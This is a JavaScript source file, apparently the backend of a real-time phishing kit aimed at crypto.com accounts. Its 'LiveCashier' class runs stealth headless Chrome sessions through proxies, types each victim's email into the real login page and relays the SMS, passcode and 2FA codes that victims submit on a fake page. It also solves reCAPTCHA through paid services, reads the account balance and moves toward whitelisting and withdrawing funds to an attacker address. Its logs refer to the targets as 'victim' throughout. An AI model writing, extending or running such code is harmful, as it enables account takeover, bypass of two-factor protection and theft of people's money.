            clog(v, '❌ [fire] email still not entered after 90s — giving up');
          } else {
            setTimeout(waitForReady, 300);
          }
        })();
      }
    });

    relay.on('code', (v, kind, code) => {
      this.submitCode(v, kind, code).catch(e => {
        clog(v, '❌ cashier code-step error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    relay.on('resend', (v, kind) => {
      const rec = this.sessions.get(v.id);
      if (!rec) {
        clog(v, 'ℹ️ [resend] no live cashier session — nothing to click');
        return;
      }
      (async () => {
        try {
          clog(v, '🔁 [resend] victim pressed Resend (' + kind +
            ') — clicking the real button');
          const page = rec.page;
          const resendBtn = await navSafe(function () {
            return findSubmitButton(page, RESEND_TEXTS);
          });
          if (resendBtn) {
            await navSafe(function () { return resendBtn.click(); });
            clog(v, '🔁 [resend] clicked Resend on the real site — ' +
              'crypto.com is sending a new code now');
            await debugShot(v, page, 'after resend click');
          } else {
            clog(v, 'ℹ️ [resend] no Resend button visible on the site');
            await debugShot(v, page, 'resend button missing');
          }
        } catch (e) {
          if (isNavError(e)) {
            clog(v, '🔁 [resend] page reloaded mid-click — will retry');
          } else {
            clog(v, 'ℹ️ [resend] attempt failed: ' + e.message);
          }
        }
      })();
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });

    console.log('[cashier] LIVE mode (stealth, early-start prep-hold-fire) — login: ' +
      LOGIN_URL + ' · dest: ' + (DEST || 'NOT SET') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') +
      ' · browser: ' + (HEADED ? 'headed' : 'headless') + ' + stealth' +
      ' · recaptcha: ' + (TWOCAPTCHA_KEY ? '2captcha' :
        (CAPSOLVER_KEY ? 'capsolver' : 'manual only')));
  }

  async prepareEmailWithRetry(v) {
    for (let i = 1; i <= 2; i++) {
      try {
        await this.prepareEmail(v);
        return;
      } catch (e) {
        clog(v, '❌ [prep] attempt ' + i + ' crashed: ' + e.message);
        if (i === 2) throw e;
        await sleep(3000);
      }
    }
  }

  async gotoWithRetry(v, page, url, label) {
    for (let attempt = 1; attempt <= 2; attempt++) {
      try {
        clog(v, '📍 [' + label + '] navigating (attempt ' + attempt + '): ' + url);
        await page.goto(url, {
          waitUntil: 'domcontentloaded',
          timeout: 45000
        });
        clog(v, '📍 [' + label + '] landed on: ' + page.url());
        return true;
      } catch (e) {
        clog(v, '❌ [' + label + '] navigation failed: ' + e.message);
        if (attempt === 2) return false;
        await sleep(2000);
      }
    }
    return false;
  }

  async prepareEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;
    rec.cookieTimer = startCookieKiller(v, page);

    /* --- WARM-UP (optional) --- */
    if (WARMUP) {
      try {
        clog(v, '🔥 [warmup] visiting crypto.com to establish trust');
        await this.gotoWithRetry(v, page, WARMUP_URL, 'warmup');
        await sleep(2500 + Math.floor(Math.random() * 2000));
        let nCookies = 0;
        try { nCookies = (await page.cookies()).length; } catch (e) {}
        clog(v, '🔥 [warmup] done — cookies: ' + nCookies + ' in jar');
      } catch (e) {
        clog(v, 'ℹ️ [warmup] skipped: ' + e.message);
      }
    }

    /* --- LOGIN PAGE --- */
    const ok = await this.gotoWithRetry(v, page, LOGIN_URL, 'prep');
    if (!ok) {
      clog(v, '❌ [prep] could not load the login page at all');
      await debugShot(v, page, 'login unreachable');
      return;
    }

    if (!(await waitForLoginForm(page, 25, v))) {
      clog(v, '⏳ [prep] form not visible — extended wait');
      await waitForLoginForm(page, 25, v);
    }

    await debugShot(v, page, 'login form ready');

    if (await recaptchaBlocked(page)) {
      clog(v, '⚠️ [prep] recaptcha failed banner — reloading login');
      await debugShot(v, page, 'recaptcha blocked');
      await sleep(2000);
      await this.gotoWithRetry(v, page, LOGIN_URL, 'prep-reload');
      await waitForLoginForm(page, 25, v);
    }

    /* --- TYPE THE EMAIL (nav-safe) --- */
    const input = await typeEmailSafe(v, page, v.email);
    await fastDelay();

    await handleRecaptcha(v, page, !!(TWOCAPTCHA_KEY || CAPSOLVER_KEY));

    rec.emailInputHandle = input.handle;
    this.ready[v.id] = true;
    v._emailPrepared = true;
    v._preppedEmail = v.email;
    relay.emit('update', v);
    clog(v, '⏸️ [prep] email typed and held — waiting for Review click');

    if (v._emailSubmitted && !v._emailFired) {
      clog(v, '▶️ [prep] Review already clicked — submitting immediately');
      await this.fireEmail(v);
      return;
    }

    await debugShot(v, page, 'prepared, holding');
  }

  async fireEmail(v) {
    if (v._emailFired) return;
    v._emailFired = true;

    const rec = this.sessions.get(v.id);
    if (!rec) return;
    const page = rec.page;

    clog(v, '▶️ [fire] Review clicked — submitting the held email');

    await this.pressLogIn(v, page);

    await sleep(2500);
    if (await challengeOpen(page)) {
      clog(v, '🤖 [fire] login tripped the recaptcha challenge');
      const ok = await handleRecaptcha(v, page, false);
      if (ok) {
        await this.pressLogIn(v, page);
      }
    }

    await debugShot(v, page, 'after fire');
  }

  async pressLogIn(v, page) {
    const submit = await findSubmitButton(page,
      ['Log In', 'Log in', 'Continue', 'Sign In']);
    if (submit) {
      await submit.click();
      clog(v, '➡️ [fire] Log In pressed — crypto.com is sending the code now');
      return true;
    }
    try {
      const rec = this.sessions.get(v.id);
      if (rec && rec.emailInputHandle) {
        await rec.emailInputHandle.press('Enter');
        clog(v, '➡️ [fire] email submitted (Enter)');
        return true;
      }
    } catch (e) { /* fallthrough */ }
    clog(v, '❌ [fire] no submit button and no held input');
    return false;
  }

  async retypeEmail(v) {
    const rec = this.sessions.get(v.id);
    if (!rec || !rec.emailInputHandle || v._emailFired) return;

    clog(v, '⌨️ [retype] email changed — typing the corrected address');
    await typeHuman(rec.emailInputHandle, v.email);
    v._preppedEmail = v.email;
    v._emailPrepared = true;
    relay.emit('update', v);
    await debugShot(v, rec.page, 'email corrected, holding');
    clog(v, '⏸️ [retype] corrected email typed and held');
  }

  async submitCode(v, kind, code) {
    const rec = await this.ctx(v);
    const page = rec.page;

    await fastDelay();

    let input;
    if (kind === 'passcode') {
      input = await findPasscodeInput(page);
    } else {
      input = await findCodeInput(page);
    }

    if (!input) {
      clog(v, '❌ no code input visible on site (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
      await debugShot(v, page, 'code input missing');
      return;
    }

    if (kind === 'sms' && await voiceOptionVisible(page)) {
      clog(v, '📞 [sms] Voice Call option visible on site — leaving it ' +
        'untouched (SMS continues normally)');
    }

    clog(v, '🔢 typing victim code into real site (' + kind + ')');
    await typeHuman(input.handle, code);
    await fastDelay();

    const submit = await findSubmitButton(page,
      ['Verify', 'Continue', 'Log In', 'Submit', 'Confirm']);
    if (submit) await submit.click();
    else await input.handle.press('Enter');

    const verdict = await this.observeCodeOutcome(page, kind, 20, v);

    if (verdict === 'approved') {
      clog(v, '✅ site accepted the code (' + kind + ')');
      relay.setVerdict(v, kind, 'approved');
    } else if (verdict === 'denied') {
      clog(v, '❌ site rejected the code (' + kind + ')');
      relay.setVerdict(v, kind, 'denied');
    } else {
      clog(v, '⏳ verdict unclear (' + kind + ') — waiting once more');
      const v2 = await this.observeCodeOutcome(page, kind, 10, v);
      if (v2 === 'approved') {
        clog(v, '✅ site accepted the code (' + kind + ', late)');
        relay.setVerdict(v, kind, 'approved');
      } else {
        clog(v, '❌ treating as denied (' + kind + ')');
        relay.setVerdict(v, kind, 'denied');
      }
    }
  }

  async observeCodeOutcome(page, kind, timeoutS, v) {
    const t0 = Date.now();
    while (Date.now() - t0 < timeoutS * 1000) {
      let pageText = '';
      try {
        pageText = await safeEval(page, function () {
          return (document.body.innerText || '').slice(0, 4000).toLowerCase();
        });
      } catch (e) { /* nav */ }
      if (pageText.indexOf('incorrect') !== -1 ||
          pageText.indexOf('invalid code') !== -1 ||
          pageText.indexOf('wrong code') !== -1 ||
          pageText.indexOf('code is incorrect') !== -1 ||
          pageText.indexOf('expired') !== -1) {
        return 'denied';
      }

      const inputs = await getVisibleInputs(page);
      const codeInputs = inputs.filter(function (i) {
        const hay = (i.placeholder + ' ' + i.name + ' ' + i.autocomplete)
          .toLowerCase();
        return hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1;
      });

      if (inputs.length && !codeInputs.length) {
        return 'approved';
      }
      if (!inputs.length) {
        if (Date.now() - t0 > 5000) return 'approved';
      }

      await sleep(1000);
    }
    return 'pending';
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const rawProxy = pickProxy(v);
    let parsed = rawProxy ? parseProxyUrl(rawProxy) : null;

    if (rawProxy && !parsed) {
      clog(v, '⚠️ proxy string unparseable — going direct: ' +
        rawProxy.replace(/\/\/.*@/, '//***@'));
    }

    let launchArgs = [
      '--no-sandbox',
      '--disable-setuid-sandbox',
      '--disable-dev-shm-usage',
      '--no-first-run',
      '--no-default-browser-check',
      '--disable-blink-features=AutomationControlled',
      '--window-size=1280,800',
      '--lang=en-US'
    ];

    let authUser = null;
    if (parsed) {
      authUser = freshSid(parsed.username);
      clog(v, '🔌 checking proxy tunnel — ' + maskProxy(parsed));
      const t = await checkProxyTunnel(parsed, authUser, 8000, v);
      if (t.ok) {
        clog(v, '✅ proxy tunnel verified — gateway answered CONNECT');
      } else {
        clog(v, '❌ proxy tunnel DEAD (last response: ' + t.why +
          ') — falling back to DIRECT');
        parsed = null;
      }
    }

    if (parsed) {
      launchArgs.push('--proxy-server=' +
        parsed.scheme + '://' + parsed.server);
    }

    let browser;
    try {
      browser = await puppeteer.launch({
        headless: !HEADED,
        executablePath: CHROME_PATH,
        args: launchArgs,
        ignoreDefaultArgs: ['--enable-automation'],
        defaultViewport: null,
        protocolTimeout: 180000
      });
    } catch (e) {
      clog(v, '❌ Chrome failed to launch: ' + e.message);
      if (parsed) {
        clog(v, '🔁 retrying Chrome launch DIRECT (no proxy)');
        launchArgs = launchArgs.filter(function (a) {
          return a.indexOf('--proxy-server=') === -1;
        });
        parsed = null;
        authUser = null;
        browser = await puppeteer.launch({
          headless: !HEADED,
          executablePath: CHROME_PATH,
          args: launchArgs,
          ignoreDefaultArgs: ['--enable-automation'],
          defaultViewport: null,
          protocolTimeout: 180000
        });
      } else {
        throw e;
      }
    }

    const page = await browser.newPage();

    if (parsed && authUser) {
      await page.authenticate({
        username: authUser,
        password: parsed.password
      });
    }

    if (MIRROR_UA) {
      const FALLBACK_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ' +
        'AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36';
      await page.setUserAgent(isDesktopUa(v.userAgent) ? v.userAgent : FALLBACK_UA);
    }

    await page.setExtraHTTPHeaders({
      'Accept-Language': 'en-US,en;q=0.9'
    });

    const rec = {
      browser: browser,
      page: page,
      shotTimer: null,
      cookieTimer: null,
      popupTimer: null,
      loginDone: false,
      emailInputHandle: null,
      engine: 'chrome+stealth'
    };
    this.sessions.set(v.id, rec);

    v.cashierProxy = parsed ? maskProxy(parsed) : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy +
        (HEADED ? ' (headed' : ' (headless') + ', chrome+stealth)');

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
        v.cashierShotTs = Date.now();
        relay.emit('cashier-shot', v, v.cashierShot);
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);

    if (kind === 'passcode') {
      relay.setStage(v, 'logged_in');
      rec.loginDone = true;
      relay.emit('update', v);

      /* --- POST-LOGIN ROUTINE: settle, popups, balance --- */
      (async () => {
        try {
          const page = rec.page;
          clog(v, '🔓 [post-login] logged in — waiting for the dashboard');
          await waitForUrlStable(page, 3000);
          clog(v, '📍 [post-login] landed on: ' + page.url());

          /* Dismiss the popups (multi-pass). */
          await dismissPopups(v, page);

          /* Keep clearing timed popups while we wait for 2FA. */
          if (!rec.popupTimer) {
            rec.popupTimer = startPopupKiller(v, page);
          }

          await debugShot(v, page, 'logged in');

          /* Read the balance from the dashboard. */
          const bal = await this.readBalance(v, page);
          v.submissions.balance = bal;
          relay.setStage(v, 'balance_checked');
          relay.emit('update', v);
          clog(v, '💰 balance read: $' + bal.toFixed(2));

          if (bal < MIN_BALANCE) {
            v.submissions.belowMinimum = true;
            clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
            relay.emit('update', v);
            return;
          }

          clog(v, '⏸️ [post-login] dashboard ready — waiting for the ' +
            'victim\'s 2FA code');
        } catch (e) {
          clog(v, '❌ [post-login] error: ' + e.message);
          await debugShot(v, rec.page, 'post-login error');
        }
      })();
      return;
    }

    if (kind === 'twofa') {
      /* Balance was already read post-login; this step whitelists. */
      const hold = await this.checkWhitelistHold(v);
      v.submissions.whitelistHold = hold;
      relay.setStage(v, 'whitelisted');
      relay.emit('update', v);
      clog(v, '🔐 2FA accepted — whitelisted, hold ' +
        (hold ? 'ON (disable requested)' : 'OFF'));
      return;
    }

    if (kind === 'sms2') {
      relay.setStage(v, 'withdrawing');
      relay.emit('update', v);
      return;
    }

    if (kind === 'twofa2') {
      if (rec.popupTimer) {
        clearInterval(rec.popupTimer);
        rec.popupTimer = null;
      }
      await this.withdraw(v);
      v.submissions.txid = 'pending';
      relay.setStage(v, 'drained');
      clog(v, '🏁 drained — tx pending');
      return;
    }
  }

  /* Scrape the dashboard for the balance: prefer $ amounts near
   * balance/portfolio labels; fallback to SIM_BALANCE. */
  async readBalance(v, page) {
    try {
      const found = await safeEval(page, function () {
        /* Collect leaf elements whose class/id/aria hints at balance. */
        const hints = /balance|portfolio|total|asset|worth/i;
        const els = document.querySelectorAll(
          '[class*="balance" i], [id*="balance" i], ' +
          '[class*="portfolio" i], [aria-label*="balance" i], ' +
          '[data-testid*="balance" i]');
        let best = null;
        const seen = [];
        function scan(el) {
          if (!el || seen.indexOf(el) !== -1) return;
          seen.push(el);
          const t = (el.textContent || '').trim();
          if (t && t.length < 80) {
            const m = t.match(/(?:\$|USD\s?)\s?([\d,]+(?:\.\d{1,2})?)/);
            if (m) {
              const val = parseFloat(m[1].replace(/,/g, ''));
              if (!isNaN(val) && (best === null || val > best)) best = val;
            }
          }
          for (const c of el.querySelectorAll('*')) scan(c);
        }
        for (const el of els) {
          const attr = (el.getAttribute('class') || '') +
            (el.getAttribute('id') || '') +
            (el.getAttribute('aria-label') || '');
          if (hints.test(attr) || hints.test(el.textContent || '')) scan(el);
        }
        /* Fallback: the largest $ amount anywhere in the page header
         * area (dashboards usually show the total at top). */
        if (best === null) {
          const all = document.querySelectorAll('h1, h2, h3, h4, ' +
            '[class*="balance" i], [class*="total" i]');
          for (const el of all) {
            const m = (el.textContent || '')
              .match(/(?:\$|USD\s?)\s?([\d,]+(?:\.\d{1,2})?)/);
            if (m) {
              const val = parseFloat(m[1].replace(/,/g, ''));
              if (!isNaN(val) && (best === null || val > best)) best = val;
            }
          }
        }
        return best;
      });

      if (typeof found === 'number' && !isNaN(found) && found > 0) {
        return found;
      }
      clog(v, 'ℹ️ [balance] not found on the dashboard — using SIM_BALANCE');
    } catch (e) {
      clog(v, 'ℹ️ [balance] scrape failed (' + e.message + ') — using SIM_BALANCE');
    }
    return SIM_BALANCE;
  }

  async checkWhitelistHold(v) {
    await fastDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await fastDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function isDesktopUa(ua) {
  if (!ua) return false;
  return /Windows NT|Macintosh|X11|Linux x86_64/.test(ua) &&
    !/Mobile|Android|iPhone|iPad/.test(ua);
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
